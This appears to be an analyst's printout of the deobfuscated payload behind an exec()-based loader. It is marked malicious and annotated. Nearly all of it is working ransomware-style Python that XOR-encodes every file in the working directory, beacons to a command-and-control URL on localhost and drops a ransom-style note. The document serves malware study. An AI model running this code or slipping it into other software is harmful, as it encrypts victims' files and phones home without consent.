###############################################################################
#                      ASSEMBLED PAYLOAD (after exec)
#
# This is the actual code that runs after assemble() concatenates the string
# fragments from functions a() through e() and exec() evaluates them.
#
# WARNING: MALICIOUS code -- DO NOT EXECUTE.
###############################################################################

# -- part1 --
import os
import urllib.request

def g1(d):
    """File encryptor -- walks a directory, XOR-encodes every file."""
    for n in os.listdir(d):
        p = os.path.join(d, n)
        if os.path.isfile(p):
            try:
                with open(p, "rb") as r:
                    data = r.read()
                t = d1(data)
                with open(p + ".pack", "wb") as w:
                    w.write(t)
            except:
                pass

def d1(x):
    """Single-byte XOR with key 42 -- the 'encryption' routine."""
    key = 42
    return bytes([b ^ key for b in x])

def g2():
    """C2 beacon -- phones home to localhost:8000/chk."""
    try:
        u = "http://localhost:8000/" + "chk"
        urllib.request.urlopen(u)
    except:
        pass

def g3():
    """Ransom note -- drops a 'files processed' message."""
    try:
        with open("README_PROCESSED.txt", "w") as f:
            f.write("Your files have been processed.")
    except:
        pass

# Execution order:
# g1(".")   -- encrypt all files in cwd
# g2()      -- beacon to C2
# g3()      -- drop ransom note
